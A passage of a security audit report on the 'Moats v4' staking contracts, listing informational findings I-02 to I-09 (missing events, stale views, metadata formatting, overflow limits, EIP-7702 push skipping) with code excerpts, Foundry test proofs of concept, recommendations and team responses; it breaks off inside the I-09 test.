function _clockStored(uint256 ts, uint256 need) internal view returns (Clocks memory c) {
    if (ts >= lastUpdate) return _clocks();
    Clocks storage k = _clockAt[ts / DAY];
    if (need & NEED_CLOCK != 0) c.clock = k.clock;
    if (need & NEED_NFT != 0) c.clockNft = k.clockNft;
    if (need & NEED_ZERO != 0) c.zero = k.zero;
}
```

`_segValue()` subtracts the segment's starting clock from the stored clock:

File: [src/MoatBase.sol#L479](https://github.com/0xminerminer/moats-v4/blob/339c158a53d8e9be954fca0d9809aa4194871e85/src/MoatBase.sol#L479)

```solidity
acc += Math.mulDiv(rate, e.clock - s.clock, CLOCK_TO_ACC);
```

## Impact

An application or indexer querying an arbitrary historical day can receive zero or an unexpected revert instead of the accumulator at that day. This can produce incorrect reward charts or historical calculations. On-chain claims and previews are unaffected.

## Proof of Concept

Save the following file as `test/audit/I02_AccAtDayView.t.sol` and run:

```bash
forge test --match-path test/audit/I02_AccAtDayView.t.sol -vv
```

```solidity
// SPDX-License-Identifier: MIT
pragma solidity 0.8.24;

import "../utils/Base.t.sol";

contract I02_AccAtDayViewTest is Base {
    uint256 day0 = T0 / 1 days;

    function test_ReturnsZeroForPastDayWithoutSnapshot() public {
        _stake(alice, 1_000e18);
        _notify(1_000e18, 30 days);
        _lock(bob, 1e18, 10 days);

        vm.warp(block.timestamp + 12 days);
        moat.sync();

        uint256 day5 = A().accAtDay(address(reward), day0 + 5);
        uint256 day10 = A().accAtDay(address(reward), day0 + 10);
        uint256 day11 = A().accAtDay(address(reward), day0 + 11);

        emit log_named_uint("day 5, no snapshot", day5);
        emit log_named_uint("day 10, lock-end snapshot", day10);
        emit log_named_uint("day 11, no snapshot", day11);

        assertEq(day5, 0);
        assertGt(day10, 0);
        assertEq(day11, 0);
    }

    function test_RevertsForPastDayWithoutSnapshot() public {
        _stake(alice, 1_000e18);
        vm.warp(block.timestamp + 1 hours);
        _notify(1_000e18, 30 days);

        vm.warp(block.timestamp + 12 days);
        moat.sync();

        vm.expectRevert(stdError.arithmeticError);
        A().accAtDay(address(reward), day0 + 5);
    }
}
```

Expected output:

```text
[PASS] test_ReturnsZeroForPastDayWithoutSnapshot()
[PASS] test_RevertsForPastDayWithoutSnapshot()
```

## Recommendation

For a past day without a stored snapshot, revert with a clear custom error. Document that historical accumulator queries support only snapshotted event days. Alternatively, reconstruct the clock for arbitrary historical days if the API is intended to support them.

## Team Response

Fixed.

# [I-03] `claimFailedReturn()` Clears Parked Balances Without Emitting an Event

## Severity

Informational Risk

## Description

When an emergency push fails, `_deliver()` records the amount in `failedReturn` and emits `EmergencyReturnFailed(holder, token, amount)`.

When the holder later calls `claimFailedReturn()`, the function clears `failedReturn`, reduces `failedReturnTotal`, and transfers the tokens. It emits no event. The only resulting log is the token's `Transfer` event, which identifies the payment recipient but does not identify the holder whose parked balance was cleared. Those addresses can differ when the holder configured a reward recipient.

## Location of Affected Code

File: [src/MoatV4Admin.sol#L367-L373](https://github.com/0xminerminer/moats-v4/blob/339c158a53d8e9be954fca0d9809aa4194871e85/src/MoatV4Admin.sol#L367-L373)

```solidity
function claimFailedReturn(address token) external viaMoat nonReentrant {
    uint256 amt = failedReturn[token][msg.sender];
    if (amt == 0) revert ZeroAmount();
    failedReturn[token][msg.sender] = 0;
    failedReturnTotal[token] -= amt;
    IERC20(token).safeTransfer(recipientOf(msg.sender), amt);
}
```

## Impact

Indexers and front ends that track parked emergency returns from Moat events cannot observe when a holder collects one. Unless they also query contract storage, they can continue displaying an already paid return as outstanding.

## Proof of Concept

Save the following file as `test/audit/I03_ClaimFailedReturnEvent.t.sol` and run:

```bash
forge test --match-path test/audit/I03_ClaimFailedReturnEvent.t.sol -vv
```

```solidity
// SPDX-License-Identifier: MIT
pragma solidity 0.8.24;

import "../utils/Base.t.sol";
import {Vm} from "forge-std/Vm.sol";

contract I03_ClaimFailedReturnEventTest is Base {
    function test_ClaimFailedReturnEmitsNoMoatEvent() public {
        _stake(alice, 1_000e18);

        vm.prank(owner);
        A().enterEmergency();

        vm.mockCallRevert(
            address(token),
            abi.encodeCall(token.transfer, (alice, 1_000e18)),
            ""
        );

        vm.prank(keeper);
        A().emergencyReturnHolders(_addrs(alice, bob));
        vm.clearMockedCalls();

        assertEq(A().failedReturn(address(token), alice), 1_000e18);

        vm.recordLogs();
        vm.prank(alice);
        A().claimFailedReturn(address(token));
        Vm.Log[] memory logs = vm.getRecordedLogs();

        assertEq(A().failedReturn(address(token), alice), 0);
        assertEq(logs.length, 1);
        assertEq(logs[0].emitter, address(token));
    }
}
```

Expected output:

```text
[PASS] test_ClaimFailedReturnEmitsNoMoatEvent()
```

## Recommendation

Emit an event when a failed return is claimed. The event should include the holder, token, recipient, and amount. Reusing `EmergencyReturned` is also sufficient if its semantics cover a later claim.

## Team Response

Fixed, the emergency mode was removed.

# [I-04] Lock Attachment Changes Are Not Announced Through ERC-4906

## Severity

Informational Risk

## Description

`MoatLockNFT` advertises ERC-4906 support by returning `true` for interface ID `0x49064906`.

The default renderer includes a lock's attachment state in both its SVG image and JSON attributes. Calling `attachLock()` therefore changes the token metadata from `"Attached": "No"` to `"Attached": "Yes"`, while calling `detachLock()` changes it back.

Neither operation emits the ERC-4906 `MetadataUpdate` event. The contract already emits this event when a lock expires and emits `BatchMetadataUpdate` when the renderer changes, but the same notification is missing when the attachment state changes.

Applications that rely on the advertised ERC-4906 interface to decide when to refresh NFT metadata can therefore continue displaying an outdated attachment state.

## Location of Affected Code

`src/MoatLockNFT.sol` advertises ERC-4906 support and exposes the notification function:

File: [src/MoatLockNFT.sol#L55-L57](https://github.com/0xminerminer/moats-v4/blob/339c158a53d8e9be954fca0d9809aa4194871e85/src/MoatLockNFT.sol#L55-L57)

```solidity
function metadataUpdated(uint256 id) external onlyMoat {
    emit MetadataUpdate(id);
}
```

File: [src/MoatLockNFT.sol#L83-L85](https://github.com/0xminerminer/moats-v4/blob/339c158a53d8e9be954fca0d9809aa4194871e85/src/MoatLockNFT.sol#L83-L85)

```solidity
function supportsInterface(bytes4 interfaceId) public view override(ERC721, IERC165) returns (bool) {
    return interfaceId == bytes4(0x49064906) || super.supportsInterface(interfaceId);
}
```

`src/PositionRenderer.sol` reads the attachment state and places it in the returned metadata:

File: [src/PositionRenderer.sol#L43](https://github.com/0xminerminer/moats-v4/blob/339c158a53d8e9be954fca0d9809aa4194871e85/src/PositionRenderer.sol#L43)

```solidity
v.attached = moat.attachedTo(id) != address(0);
```

File: [src/PositionRenderer.sol#L68](https://github.com/0xminerminer/moats-v4/blob/339c158a53d8e9be954fca0d9809aa4194871e85/src/PositionRenderer.sol#L68)

```solidity
v.attached ? string.concat(v.status, " - attached") : v.status,
```

File: [src/PositionRenderer.sol#L106-L107](https://github.com/0xminerminer/moats-v4/blob/339c158a53d8e9be954fca0d9809aa4194871e85/src/PositionRenderer.sol#L106-L107)

```solidity
'"},{"trait_type":"Attached","value":"',
v.attached ? "Yes" : "No",
```

`src/MoatV4Admin.sol` changes the attachment state and moves the NFT without calling `metadataUpdated(id)`:

File: [src/MoatV4Admin.sol#L267-L273](https://github.com/0xminerminer/moats-v4/blob/339c158a53d8e9be954fca0d9809aa4194871e85/src/MoatV4Admin.sol#L267-L273)

```solidity
attachedTo[id] = msg.sender;
_settlePositionFor(id, msg.sender); // rewards so far (unboosted); starts its NFT boost debts now
_attachedIndex[id] = len;
ids.push(id);
_setLockBoost(id, accountBoost[msg.sender].nftBps);
nft.moatMove(msg.sender, address(this), id);
emit LockAttached(msg.sender, id);
```

Detachment also changes the state without an ERC-4906 notification:

File: [src/MoatV4Admin.sol#L280-L282](https://github.com/0xminerminer/moats-v4/blob/339c158a53d8e9be954fca0d9809aa4194871e85/src/MoatV4Admin.sol#L280-L282)

```solidity
_settlePositionFor(id, msg.sender);
_detach(id, msg.sender);
_lockNFT().moatMove(address(this), msg.sender, id);
```

`src/MoatBase.sol` clears the value used by the renderer:

File: [src/MoatBase.sol#L774-L775](https://github.com/0xminerminer/moats-v4/blob/339c158a53d8e9be954fca0d9809aa4194871e85/src/MoatBase.sol#L774-L775)

```solidity
delete attachedTo[id];
emit LockDetached(account, id);
```

## Impact

NFT marketplaces and indexers that rely on ERC-4906 notifications may retain an outdated image or `Attached` attribute after a lock is attached or detached. Accounting, custody, and withdrawals are unaffected.

## Proof of Concept

1. Create a lock while the default renderer is configured.
2. Call `tokenURI(id)` and observe that its JSON contains `"Attached":"No"`.
3. Call `attachLock(id)`.
4. Call `tokenURI(id)` again and observe that its JSON now contains `"Attached":"Yes"`.
5. Inspect the attachment transaction logs. It emits the protocol attachment event and an ERC-721 `Transfer`, but no ERC-4906 `MetadataUpdate` or `BatchMetadataUpdate`.
6. Call `detachLock(id)`. The metadata returns to `"Attached":"No"`, again without an ERC-4906 metadata-update event.

The JSON metadata therefore changes twice without the notification advertised by the NFT's ERC-4906 interface.

## Recommendation

Call `_lockNFT().metadataUpdated(id)` after a successful attachment and after a successful detachment of a surviving Lockup NFT. Add regression tests that verify `MetadataUpdate(id)` is emitted for both state changes.

## Team Response

Fixed.

# [I-05] Lock Metadata Drops Fractional Amounts for One-Decimal Staking Tokens

## Severity

Informational Risk

## Description

`PositionRenderer` displays lock amounts and points with two decimal places. Its formatting logic handles tokens with at least two decimals correctly, but it discards the fractional part of tokens with exactly one decimal.

When the staking token has one decimal, `_fmt()` calculates the whole-token portion correctly but always sets the displayed fractional portion to zero. Moats accept staking tokens with any decimal count from 0 to 18, so one-decimal tokens are valid protocol inputs.

For example, 19 raw units of a one-decimal token represent `1.9` tokens, but the on-chain JSON metadata and SVG display `1.00`.

The stored position, reward accounting, and withdrawal amount remain correct because the issue is limited to the metadata renderer.

## Location of Affected Code

`src/PositionRenderer.sol` discards the fractional portion whenever the token has fewer than two decimals:

File: [src/PositionRenderer.sol#L126-L130](https://github.com/0xminerminer/moats-v4/blob/339c158a53d8e9be954fca0d9809aa4194871e85/src/PositionRenderer.sol#L126-L130)

```solidity
function _fmt(uint256 amount, uint8 dec) internal pure returns (string memory) {
    uint256 whole = amount / 10 ** dec;
    uint256 cents = dec >= 2 ? (amount / 10 ** (dec - 2)) % 100 : 0;
    return string.concat(whole.toString(), ".", _two(cents));
}
```

The Moat constructor accepts a staking token with one decimal:

File: [src/MoatV4.sol#L73-L76](https://github.com/0xminerminer/moats-v4/blob/339c158a53d8e9be954fca0d9809aa4194871e85/src/MoatV4.sol#L73-L76)

```solidity
uint8 dec = IERC20Metadata(stakingToken_).decimals();
if (dec > 18) revert BadDecimals();
stakingToken = IERC20(stakingToken_);
scale = 10 ** (18 - dec);
```

The incorrectly formatted values are used for both the lock amount and its points:

File: [src/PositionRenderer.sol#L48-L50](https://github.com/0xminerminer/moats-v4/blob/339c158a53d8e9be954fca0d9809aa4194871e85/src/PositionRenderer.sol#L48-L50)

```solidity
uint8 dec = t.decimals();
v.amt = _fmt(amount, dec);
v.pts = _fmt(points / scale, dec); // points in token units
```

## Impact

Lockup NFT metadata understates fractional amounts and points for one-decimal staking tokens. Wallets, marketplaces, and users reading the on-chain metadata can see values that do not match the actual position. Protocol accounting and withdrawals are unaffected.

## Proof of Concept

For a one-decimal staking token and a lock containing 19 raw units, `_fmt()` evaluates as follows:

```text
dec = 1
amount = 19

whole = 19 / 10 = 1
cents = 0 because dec < 2

rendered value = "1.00"
correct value  = "1.90"
```

The same error affects the formatted points value.

## Recommendation

Convert tenths into hundredths when `dec == 1`:

```solidity
function _fmt(uint256 amount, uint8 dec) internal pure returns (string memory) {
    uint256 whole = amount / 10 ** dec;
    uint256 cents;

    if (dec >= 2) {
        cents = (amount / 10 ** (dec - 2)) % 100;
    } else if (dec == 1) {
        cents = (amount % 10) * 10;
    }

    return string.concat(whole.toString(), ".", _two(cents));
}
```

Add formatting tests for tokens with 0, 1, 2, and more than 2 decimals.

## Team Response

Fixed.

# [I-06] `effectivePoints()` Includes Expired Lock Bonuses Until Synchronization

## Severity

Informational Risk

## Description

`effectivePoints()` is documented as returning the points that currently earn rewards, but it directly returns the cached `totalPoints` and `totalNftPoints` values.

When a lock expires, its bonus points are scheduled to be removed at the lock's end day. The cached totals are updated only when `_updateGlobalTo()` processes that day during `sync()` or another state-changing operation.

Consequently, after a lock expires but before the next synchronization, `effectivePoints()` still includes the expired lock bonus. At the same time, `MoatLens.lockInfo()` reports the lock at its current 1x point value and reward previews simulate the expiry without changing storage. These public views therefore return inconsistent point totals for the same current state.

## Location of Affected Code

`src/MoatBase.sol` returns the cached totals without simulating pending expiries:

File: [src/MoatBase.sol#L325-L328](https://github.com/0xminerminer/moats-v4/blob/339c158a53d8e9be954fca0d9809aa4194871e85/src/MoatBase.sol#L325-L328)

```solidity
/// Points that currently earn: base points, plus NFT boost points while the NFT boost is on.
function effectivePoints() public view returns (uint256) {
    return totalPoints + (nftBoostOn ? totalNftPoints : 0);
}
```

Expired bonuses are removed only when `_updateGlobalTo()` processes their end day:

File: [src/MoatBase.sol#L362-L384](https://github.com/0xminerminer/moats-v4/blob/339c158a53d8e9be954fca0d9809aa4194871e85/src/MoatBase.sol#L362-L384)

```solidity
for (uint256 day = _nextEventDay(t / DAY + 1, last); day <= last; day = _nextEventDay(day + 1, last)) {
    DayInfo memory d = _days[day];
    if (d.bonus == 0 && d.nftBonus == 0 && !d.streamEnd) continue;
    uint256 b = day * DAY;
    _advance(c, b - t, on ? tp + tn : tp, on);
    t = b;
    // Snapshot. A field still at 0 is left unwritten: an unwritten slot already reads as 0.
    Clocks storage k = _clockAt[day];
    k.clock = c.clock;
    if (c.clockNft != 0) k.clockNft = c.clockNft;
    if (c.zero != 0) k.zero = c.zero;
    tp -= d.bonus;
    tn -= d.nftBonus;
    moved = true;
}
// code
if (moved) {
    totalPoints = tp;
    totalNftPoints = tn;
}
```

By comparison, `src/MoatLens.sol` applies expiry immediately from the current timestamp:

File: [src/MoatLens.sol#L58-L61](https://github.com/0xminerminer/moats-v4/blob/339c158a53d8e9be954fca0d9809aa4194871e85/src/MoatLens.sol#L58-L61)

```solidity
i.expired = block.timestamp >= end;
i.amount = amount;
uint256 base = amount * moat.scale();
i.points = i.expired ? base : points;
```

## Impact

Applications that use `effectivePoints()` as the current reward denominator can display an inflated total point supply and understate holders' apparent reward shares. They can also show values inconsistent with the current per-lock information returned by `MoatLens.lockInfo()`.

On-chain reward distribution is unaffected because state-changing reward operations synchronize first and reward previews independently simulate pending expiries.

## Proof of Concept

1. Create a lock for `1,000` tokens with a one-day duration. Before expiry, its points are greater than its `1,000` base points.
2. Record `effectivePoints()` while this is the only position.
3. Advance `block.timestamp` to the lock's end without calling `sync()` or another state-changing Moat function.
4. Call `MoatLens.lockInfo()` for the lock. It reports `expired == true` and exactly `1,000` base points.
5. Call `effectivePoints()`. It still returns the larger pre-expiry point total.
6. Call `sync()`, then call `effectivePoints()` again. It now returns `1,000` points and agrees with `lockInfo()`.

This demonstrates that the getter described as current retains the expired bonus until a separate synchronization transaction updates storage.

## Recommendation

Expose a current effective-points preview that simulates pending lock expiries before returning the total. Alternatively, rename or document `effectivePoints()` as a cached value at `lastUpdate` and direct integrations to a separate current-value preview.

## Team Response

Fixed.

# [I-07] sTokens Recovered From the Moat Leave Their Accrued Rewards Permanently Stranded

## Severity

Informational Risk

## Description

The README's notes for the Safe say that `sweepSurplus()` recovers "tokens sent to the Moat by mistake (sTokens sent to a Moat's own address included). Return them to whoever sent them."

The sTokens do come back. The sToken is neither the staking token nor a reward token, so `surplusOf(sToken)` reserves nothing and the Safe can sweep the whole balance.

But while they sit at the Moat's address, the points clock treats them like any other balance. `onBalanceMove()` checkpoints the Moat's address as the receiver and gives it their points, so the Moat's own address earns rewards. The Moat never calls `claim()` for itself, and `surplusOf()` keeps those rewards reserved in `notified - claimed`. They can be neither claimed nor swept. The sender gets the sTokens back, but not what they earned until the sweep.

The Lockup NFT refuses plain transfers to the Moat for this reason ("a plain transfer there would strand it"). The receipt tokens have no such check.

## Location of Affected Code

File: [README.md](https://github.com/0xminerminer/moats-v4/blob/339c158a53d8e9be954fca0d9809aa4194871e85/README.md)

- Notes for the Safe, **Surplus** (L65-L68)

File: [src/MoatV4.sol#L161-L187](https://github.com/0xminerminer/moats-v4/blob/339c158a53d8e9be954fca0d9809aa4194871e85/src/MoatV4.sol#L161-L187)

```solidity
/// sToken / bToken hook, called before balances change. Points (and the NFT boost on them) follow the
/// balance; both sides are checkpointed first.
function onBalanceMove(address from, address to, uint256 amount) external {
    // ...
    if (to != address(0)) {
        uint256 old = pointsOf(to);
        _checkpointWith(to, old);
        totalPoints += pts;
        _refreshAccountBoost(to, old + pts);
    }
}
```

File: [src/MoatV4Admin.sol#L182-L194](https://github.com/0xminerminer/moats-v4/blob/339c158a53d8e9be954fca0d9809aa4194871e85/src/MoatV4Admin.sol#L182-L194)

```solidity
function surplusOf(address token) public view viaMoat returns (uint256) {
    uint256 reserved = failedReturnTotal[token];
    Reward storage r = _rewards[token];
    if (r.exists) {
        reserved += r.notified - r.claimed;
        // ...
    }
    // ...
    uint256 bal = IERC20(token).balanceOf(address(this));
    return bal > reserved ? bal - reserved : 0;
}
```

File: [src/MoatLockNFT.sol#L76-L77](https://github.com/0xminerminer/moats-v4/blob/339c158a53d8e9be954fca0d9809aa4194871e85/src/MoatLockNFT.sol#L76-L77)

```solidity
// Only attachLock puts a lock into the Moat; a plain transfer there would strand it.
if (to == address(moat)) revert NotAuthorized();
```

## Impact

A holder who sends sTokens to the Moat by mistake loses everything those sTokens earn until the Safe sweeps and returns them, and those rewards stay locked in the Moat for good. Other holders are diluted exactly as if the sender still held the sTokens, so they lose nothing more. The severity is Informational because it takes a user mistake, and the README's promise does hold for the sTokens themselves.

## Proof of Concept

1. Alice and Bob each stake 100. Alice sends her 100 sTokens to the Moat's address by mistake.
2. The rewards admin streams 9,000 RWD over 90 days.
3. On day 30 the Safe sweeps the 100 sTokens and returns them to Alice, as the README says.
4. At the end, the Moat's own address is owed 1,500 RWD, half of the first 30 days. Alice receives 3,000 and Bob 4,500, and the Safe can sweep nothing.

Save the file below as `test/audit/I07_STokensSentToMoat.t.sol` and run:

```bash
forge test --match-path test/audit/I07_STokensSentToMoat.t.sol -vv
```

```solidity
// SPDX-License-Identifier: MIT
pragma solidity 0.8.24;

import "../utils/Base.t.sol";

/// [I-07] README (notes for the Safe): sweepSurplus recovers "tokens sent to the Moat by mistake (sTokens sent to a
/// Moat's own address included). Return them to whoever sent them." The sTokens come back, but what they earned
/// while they sat at the Moat is owed to the Moat's own address. The Moat never claims, and sweepSurplus keeps the
/// amount reserved (notified - claimed), so it is stranded for good.
contract I07_STokensSentToMoatTest is Base {
    function test_I07_SweptSTokensComeBackWithoutTheirRewards() public {
        _stake(alice, 100e18);
        _stake(bob, 100e18);
        MoatReceiptToken st = sTok();
        vm.prank(alice);
        st.transfer(address(moat), 100e18); // a mistake: sent to the Moat's own address

        _notify(9_000e18, 90 days); // 100 RWD a day
        vm.warp(T0 + 30 days);
        uint256 s0 = st.balanceOf(owner);
        vm.prank(owner);
        A().sweepSurplus(address(st));
        uint256 sweptS = st.balanceOf(owner) - s0;
        vm.prank(owner);
        st.transfer(alice, sweptS); // the Safe returns them, as the README says

        vm.warp(T0 + 91 days);
        uint256 moatOwed = A().previewAccount(address(moat), address(reward));
        uint256 aGot = _claimAll(alice, _noIds());
        uint256 bGot = _claimAll(bob, _noIds());
        uint256 rSurplus = A().surplusOf(address(reward));
        emit log_named_decimal_uint("sTokens swept back to alice               ", sweptS, 18);
        emit log_named_decimal_uint("RWD owed to the Moat's address (stranded) ", moatOwed, 18);
        emit log_named_decimal_uint("alice claimed (days 30-90 only)           ", aGot, 18);
        emit log_named_decimal_uint("bob claimed                               ", bGot, 18);
        emit log_named_decimal_uint("RWD the Safe can sweep                    ", rSurplus, 18);
        assertEq(sweptS, 100e18);
        assertApproxEqAbs(moatOwed, 1_500e18, 1e6, "half of 30 days' emission");
        assertEq(rSurplus, 0, "not recoverable");
    }
}
```

Output:

```text
[PASS] test_I07_SweptSTokensComeBackWithoutTheirRewards()
Logs:
  sTokens swept back to alice               : 100.000000000000000000
  RWD owed to the Moat's address (stranded) : 1499.999999999999999999
  alice claimed (days 30-90 only)           : 2999.999999999999999999
  bob claimed                               : 4499.999999999999999999
  RWD the Safe can sweep                    : 0.000000000000000000
```

## Recommendation

- **Refuse receipt transfers to the Moat itself**, as the Lockup NFT does. In `onBalanceMove()`:

  ```solidity
  if (to == address(this)) revert NotAuthorized();
  ```

  The Moat never needs to hold its own receipts: unstaking and emergency returns burn them.

- **Or let the sweep return the rewards too.** When the Safe sweeps the sToken, checkpoint the Moat's own address and move what it is owed into surplus (`claimed += owed`, then `owed = 0`), so the Safe can return both.
- **Otherwise, correct the README:** only the sTokens come back, not what they earned.

## Team Response

Fixed.

# [I-08] Per-Day Point Fields Can Block New Locks and Boost Increases at Extreme Supplies

## Severity

Informational Risk

## Description

For each end day, `DayInfo` stores two totals:

- `bonus` (a `uint128`): the multiplier points above 1× of the locks ending that day;
- `nftBonus` (a `uint120`): the NFT boost points of the attached locks ending that day.

`lock()` adds to `bonus` through `SafeCast.toUint128`, and `_setLockBoost()` adds to `nftBonus` through `SafeCast.toUint120`. A call that would push a day's total past the type's maximum reverts.

Points are normalized to 18 decimals: `base = amount × 10^(18 − decimals)`. That gives these bounds per lock:

- its bonus is at most 4 × base, since `MAX_MULT` is 5e18;
- its NFT boost points are at most 5 × base, at the +100% maximum boost.

So the limits are reached only at very large amounts ending on a single day:

- **`bonus`:** about 8.5e19 whole tokens (normalized) locked at the maximum multiplier;
- **`nftBonus`:** about 2.7e17 whole tokens attached at 5× with a +100% boost.

The `nftBonus` bound is about 300 times smaller than the `bonus` bound. It is within the total supply of a few very-high-supply tokens.

Only additions are checked. Exits (`_closePosition()`), detaches, boost decreases and the day walk all subtract, so they are unaffected.

## Location of Affected Code

File: [src/MoatBase.sol#L124-L128](https://github.com/0xminerminer/moats-v4/blob/339c158a53d8e9be954fca0d9809aa4194871e85/src/MoatBase.sol#L124-L128)

```solidity
struct DayInfo {
    uint128 bonus; // lock multiplier points (points above 1x) of locks ending this day
    uint120 nftBonus; // NFT boost points of attached locks ending this day
    bool streamEnd; // some stream ends at this day boundary
}
```

File: [src/MoatV4.sol#L236-L258](https://github.com/0xminerminer/moats-v4/blob/339c158a53d8e9be954fca0d9809aa4194871e85/src/MoatV4.sol#L236-L258)

```solidity
uint256 base = received * scale;
uint256 points = (base * lockMultiplier(duration)) / 1e18;
// ...
DayInfo storage d = _days[end / DAY];
d.bonus = SafeCast.toUint128(uint256(d.bonus) + points - base);
```

File: [src/MoatBase.sol#L724-L732](https://github.com/0xminerminer/moats-v4/blob/339c158a53d8e9be954fca0d9809aa4194871e85/src/MoatBase.sol#L724-L732)

```solidity
function _setLockBoost(uint256 id, uint256 nBps) internal {
    Position storage p = positions[id];
    uint256 oldN = positionNftPoints[id];
    uint256 newN = p.expired ? 0 : (p.points * nBps) / BPS;
    if (newN == oldN) return;
    if (!p.expired) {
        DayInfo storage d = _days[p.end / DAY];
        d.nftBonus = SafeCast.toUint120(uint256(d.nftBonus) + newN - oldN);
    }
```

## Impact

Once a day's total is near its limit:

- `lock()` reverts for any duration that ends on that day;
- `attachLock()` reverts for a lock ending on that day;
- an NFT boost increase reverts for any account with an attached lock ending on that day. This is `setNftBoost()`, reached through the module's `stake()`. Because `setNftBoost()` loops over every attached lock, one such lock blocks the account's whole boost increase.

Exits, claims, detaches and boost decreases keep working. Reaching either limit needs amounts far beyond realistic holdings, so this is informational.

## Proof of Concept

Save the file below as `test/audit/I08_DayInfoBounds.t.sol` and run:

```bash
forge test --match-path test/audit/I08_DayInfoBounds.t.sol -vv
```

```solidity
// SPDX-License-Identifier: MIT
pragma solidity 0.8.24;

import "../utils/Base.t.sol";
import {SafeCast} from "@openzeppelin/contracts/utils/math/SafeCast.sol";
import {NftBoostModule} from "../../src/NftBoostModule.sol";
import {MockERC721} from "../utils/Mocks.sol";

/// [I-08] DayInfo.bonus (uint128) and DayInfo.nftBonus (uint120) are totals per end day. Past their maximum,
/// new locks and boost increases touching that day revert. Exits and boost decreases are unaffected.
contract I08_DayInfoBoundsTest is Base {
    uint256 constant DUR = 730 days; // MAX_LOCK: 5x multiplier, so bonus = 4 x base

    function test_I08_LockToAFullDayReverts() public {
        uint256 a = 8e37; // bonus 3.2e38, just under type(uint128).max (~3.40e38)
        token.mint(alice, a);
        vm.prank(alice);
        uint256 idA = moat.lock(a, DUR);

        uint256 b = 1e37; // 4e37 more bonus on the same end day
        token.mint(bob, b);
        uint256 m = moat.lockMultiplier(DUR);
        uint256 total = (a * m) / 1e18 - a + (b * m) / 1e18 - b;
        vm.expectRevert(abi.encodeWithSelector(SafeCast.SafeCastOverflowedUintDowncast.selector, 128, total));
        vm.prank(bob);
        moat.lock(b, DUR);

        vm.prank(bob);
        moat.lock(b, DUR - 1 days); // another end day still works

        vm.prank(alice);
        moat.earlyExitLock(idA); // exits are unaffected
    }

    function test_I08_BoostIncreaseOnAFullDayReverts() public {
        NftBoostModule mod = new NftBoostModule(address(moat));
        MockERC721 col = new MockERC721();
        vm.startPrank(owner);
        A().setNftBoostModule(address(mod));
        mod.setMaxBpsPerAccount(10_000);
        mod.setCollection(address(col), 10_000); // +100%
        A().setNftBoostOn(true);
        vm.stopPrank();

        // Alice: an attached lock with 1e36 points, then +100%: that day's nftBonus is 1e36 (max ~1.33e36).
        uint256 a = 2e35;
        token.mint(alice, a);
        col.mint(alice, 1);
        vm.startPrank(alice);
        uint256 idA = moat.lock(a, DUR);
        A().attachLock(idA);
        col.setApprovalForAll(address(mod), true);
        mod.stake(address(col), 1);
        vm.stopPrank();

        // Bob: an attached lock ending the same day. His boost increase takes the day past the maximum.
        uint256 b = 1e35;
        token.mint(bob, b);
        col.mint(bob, 2);
        uint256 m = moat.lockMultiplier(DUR);
        uint256 total = (a * m) / 1e18 + (b * m) / 1e18;
        vm.startPrank(bob);
        uint256 idB = moat.lock(b, DUR);
        A().attachLock(idB);
        col.setApprovalForAll(address(mod), true);
        vm.expectRevert(abi.encodeWithSelector(SafeCast.SafeCastOverflowedUintDowncast.selector, 120, total));
        mod.stake(address(col), 2);
        vm.stopPrank();

        vm.prank(alice);
        mod.unstake(address(col), 1); // boost decreases are unaffected
    }
}
```

Output:

```text
[PASS] test_I08_BoostIncreaseOnAFullDayReverts()
[PASS] test_I08_LockToAFullDayReverts()
```

## Recommendation

Widen both fields. `DayInfo` can use one slot for `bonus` and a second slot for `nftBonus` and `streamEnd`, so that both totals get the same headroom as `totalPoints`. The catch-up walk would then read two slots per event day instead of one, about 2.1k gas more per day on top of the existing catch-up costs. If that cost is not acceptable, keep the current widths and document the per-day limits.

## Team Response

Fixed.

# [I-09] Emergency Return Pushes Skip EIP-7702 Delegated EOAs

## Severity

Informational Risk

## Description

In an emergency, anyone can push funds back to holders with `emergencyReturnLocks()` and `emergencyReturnHolders()`. Both skip every holder for which `_skipPush()` returns true, which is any address that has code and no reward recipient.

Under [EIP-7702](https://eips.ethereum.org/EIPS/eip-7702), a delegated EOA stores the 23-byte delegation designator in its code field: `0xef0100 || implementation`. `_skipPush()` therefore treats it like a DEX pool and skips it, although its owner holds the key and can use pushed tokens normally.

## Location of Affected Code

File: [src/MoatV4Admin.sol#L416-L419](https://github.com/0xminerminer/moats-v4/blob/339c158a53d8e9be954fca0d9809aa4194871e85/src/MoatV4Admin.sol#L416-L419)

```solidity
/// Contracts (DEX pools, vaults) cannot use pushed tokens unless they chose a recipient.
function _skipPush(address holder) internal view returns (bool) {
    return holder.code.length > 0 && rewardRecipient[holder] == address(0);
}
```

File: [src/MoatV4Admin.sol#L341-L363](https://github.com/0xminerminer/moats-v4/blob/339c158a53d8e9be954fca0d9809aa4194871e85/src/MoatV4Admin.sol#L341-L363)

```solidity
function emergencyReturnLocks(uint256[] calldata lockIds) external viaMoat nonReentrant {
    // ...
    for (uint256 i; i < lockIds.length; ++i) {
        // ...
        address h = _holderOf(id);
        if (_skipPush(h)) continue;
        // ...
    }
}

/// Anyone (push) may process holders. Funds go to each holder, never the caller.
/// Run emergencyReturnLocks first so lock rewards are included.
function emergencyReturnHolders(address[] calldata holders) external viaMoat nonReentrant {
    // ...
    for (uint256 i; i < holders.length; ++i) {
        if (_skipPush(holders[i])) continue;
        // ...
    }
}
```

## Impact

Holders whose wallet uses an EIP-7702 delegation get nothing from push returns by the Safe or by keepers. Pushes exist for exactly the holders who aren't watching.

Their funds stay safe in the Moat, and they can still pull them with `emergencyWithdraw()`. But as 7702 wallets spread, more holders fall outside the push. Informational.

## Proof of Concept

1. Alice stakes and locks, then her EOA gets a 7702 delegation designator. In the test it is installed with `vm.etch`.
2. The Safe enters emergency and a keeper pushes returns for Alice and for Bob, who uses a plain EOA.
3. Bob receives his principal and rewards. Alice receives nothing: her stake and her lock are still in the Moat.
4. Alice's own `emergencyWithdraw()` returns everything.

Save the file below as `test/audit/I09_EmergencyPush7702.t.sol` and run:

```bash
forge test --match-path test/audit/I09_EmergencyPush7702.t.sol -vv
```

```solidity
// SPDX-License-Identifier: MIT
pragma solidity 0.8.24;

import "../utils/Base.t.sol";

/// [I-09] _skipPush treats any address with code as a contract. Under EIP-7702 an EOA that has delegated
/// to a smart-account implementation has code (0xef0100 || implementation, 23 bytes), so emergency pushes
/// skip it like a DEX pool. vm.etch installs exactly that delegation designator.
contract I09_EmergencyPush7702Test is Base {
    address constant WALLET_IMPL = address(0x7702);

    function _delegate(address eoa) internal {
        vm.etch(eoa, abi.encodePacked(hex"ef0100", WALLET_IMPL));
        assertEq(eoa.code.length, 23, "delegation designator");
    }

    function test_I09_PushSkipsDelegatedEoa() public {
